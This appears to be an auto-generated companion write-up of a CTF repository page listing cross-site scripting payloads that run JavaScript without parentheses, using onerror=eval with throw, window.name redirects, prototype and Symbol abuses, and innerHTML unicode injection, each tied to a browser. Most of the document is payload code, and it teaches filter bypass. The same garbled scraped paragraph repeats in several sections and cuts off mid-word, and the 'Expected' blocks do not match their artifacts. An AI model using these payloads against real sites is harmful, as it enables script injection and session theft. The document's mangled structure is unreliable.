# XSS Without parentheses ()

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-780DDB8B4D456F81`
> Repository: thezakman/CTF-Heaven
> Original path: Attacks/XSS-without-parentheses.md
> Source: https://github.com/thezakman/CTF-Heaven/blob/c745137481e79cb59b193fe95865d50a70957975/Attacks/XSS-without-parentheses.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF Heaven
**Difficulty:** 

## Description

alert23 window.name="javascript:alert(23)"; location="xss.html"; xss.html location=name terjanq window.name="alert(23)"; location="xss.html"; xss.html Functiona${name} Garethheyes onerror=alert;throw 23; Only Chrome Garethheyes onerror=eval;throw'=alert\x2823\x29'; Garethheyes {onerror=alert}throw 23 terjanq xss_redir.html terjanq throw/a/,Uncaught=1,g=alert,a=g+0,onerror=eval,/1/g+a[14]+[23,331,337]+a[15] Only Firefox Garethheyes {onerror=eval}throw{lineNumber:1,columnNumber:1,fileName:'',message:'alert\x2823\x29'} ycam cgvwzq https://demo.vwzq.net/lol.html Renwa Renwa If the page is frameable Renwa user00239123 document.location='javascript:alert%2823%29' Only IE matt example.com/xss# docu

## Concept

alert23 window.name="javascript:alert(23)"; location="xss.html"; xss.html location=name terjanq window.name="alert(23)"; location="xss.html"; xss.html Functiona${name} Garethheyes onerror=alert;throw 23; Only Chrome Garethheyes onerror=eval;throw'=alert\x2823\x29'; Garethheyes {onerror=alert}throw 23 terjanq xss_redir.html terjanq throw/a/,Uncaught=1,g=alert,a=g+0,onerror=eval,/1/g+a[14]+[23,331,337]+a[15] Only Firefox Garethheyes {onerror=eval}throw{lineNumber:1,columnNumber:1,fileName:'',message:'alert\x2823\x29'} ycam cgvwzq https://demo.vwzq.net/lol.html Renwa Renwa If the page is frameable Renwa user00239123 document.location='javascript:alert%2823%29' Only IE matt example.com/xss# docu

## Objective

Reproduce the documented solution for XSS Without parentheses () and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- All the POC's are alert box with number 23
- All the POC's are alert box with number 23 (command 2)
- All the POC's are alert box with number 23 (command 3)

## Phases

### analysis: All the POC's are alert box with number 23

alert23 window.name="javascript:alert(23)"; location="xss.html"; xss.html location=name terjanq window.name="alert(23)"; location="xss.html"; xss.html Functiona${name} Garethheyes onerror=alert;throw 23; Only Chrome Garethheyes onerror=eval;throw'=alert\x2823\x29'; Garethheyes {onerror=alert}throw 23 terjanq xss_redir.html terjanq throw/a/,Uncaught=1,g=alert,a=g+0,onerror=eval,/1/g+a[14]+[23,331,337]+a[15] Only Firefox Garethheyes {onerror=eval}throw{lineNumber:1,columnNumber:1,fileName:'',messa

Documented artifact:
window.name='1;var Uncaught=1;alert(23)';
location='xss_short.html';

**Expected:** {onerror=eval}throw/0/+name
...
example.com/xss#*/;alert(23);
...

// chrome + firefox

throw[onerror=eval][e=[x=/-alert(1)/.source]]=0[e.lineNumber=e.columnNumber=e.fileName=e.message=x]=e

// firefox

onhashchange=setTimeout,HashChangeEvent.prototype[Symbol.toStringTag]=/=alert(2)/.source,location.hash=1

// chrome + firefox

Array.prototype[Symbol.hasInstance]=eval,'alert(3)'instanceof[]

// chrome

[onerror=eval][TypeError.prototype.name='=/']['/-alert(4)//']

// chrome

onerror=eval,ReferenceError.prototype.name='=alert(5)//',lol

### analysis: All the POC's are alert box with number 23 (command 2)

alert23 window.name="javascript:alert(23)"; location="xss.html"; xss.html location=name terjanq window.name="alert(23)"; location="xss.html"; xss.html Functiona${name} Garethheyes onerror=alert;throw 23; Only Chrome Garethheyes onerror=eval;throw'=alert\x2823\x29'; Garethheyes {onerror=alert}throw 23 terjanq xss_redir.html terjanq throw/a/,Uncaught=1,g=alert,a=g+0,onerror=eval,/1/g+a[14]+[23,331,337]+a[15] Only Firefox Garethheyes {onerror=eval}throw{lineNumber:1,columnNumber:1,fileName:'',messa

Documented artifact:
throw/**/onerror=Uncaught=eval,e={lineNumber:1,columnNumber:1,fileName:'',message:'/*'+location.hash},typeof/**/InstallTrigger!='undefined'?e:e.message

**Expected:** {onerror=eval}throw/0/+name
...
example.com/xss#*/;alert(23);
...

// chrome + firefox

throw[onerror=eval][e=[x=/-alert(1)/.source]]=0[e.lineNumber=e.columnNumber=e.fileName=e.message=x]=e

// firefox

onhashchange=setTimeout,HashChangeEvent.prototype[Symbol.toStringTag]=/=alert(2)/.source,location.hash=1

// chrome + firefox

Array.prototype[Symbol.hasInstance]=eval,'alert(3)'instanceof[]

// chrome

[onerror=eval][TypeError.prototype.name='=/']['/-alert(4)//']

// chrome

onerror=eval,ReferenceError.prototype.name='=alert(5)//',lol

### analysis: All the POC's are alert box with number 23 (command 3)

alert23 window.name="javascript:alert(23)"; location="xss.html"; xss.html location=name terjanq window.name="alert(23)"; location="xss.html"; xss.html Functiona${name} Garethheyes onerror=alert;throw 23; Only Chrome Garethheyes onerror=eval;throw'=alert\x2823\x29'; Garethheyes {onerror=alert}throw 23 terjanq xss_redir.html terjanq throw/a/,Uncaught=1,g=alert,a=g+0,onerror=eval,/1/g+a[14]+[23,331,337]+a[15] Only Firefox Garethheyes {onerror=eval}throw{lineNumber:1,columnNumber:1,fileName:'',messa

Documented artifact:
document.body.innerText="\u003cimg src=x onerror=alert\u002823\u0029\u003e";
document.body.innerHTML=document.body.innerText;

**Expected:** {onerror=eval}throw/0/+name
...
example.com/xss#*/;alert(23);
...

// chrome + firefox

throw[onerror=eval][e=[x=/-alert(1)/.source]]=0[e.lineNumber=e.columnNumber=e.fileName=e.message=x]=e

// firefox

onhashchange=setTimeout,HashChangeEvent.prototype[Symbol.toStringTag]=/=alert(2)/.source,location.hash=1

// chrome + firefox

Array.prototype[Symbol.hasInstance]=eval,'alert(3)'instanceof[]

// chrome

[onerror=eval][TypeError.prototype.name='=/']['/-alert(4)//']

// chrome

onerror=eval,ReferenceError.prototype.name='=alert(5)//',lol

## Source

- Repository: `thezakman/CTF-Heaven`
- Path: `Attacks/XSS-without-parentheses.md`
- Commit: `c745137481e79cb59b193fe95865d50a70957975`
- URL: https://github.com/thezakman/CTF-Heaven/blob/c745137481e79cb59b193fe95865d50a70957975/Attacks/XSS-without-parentheses.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
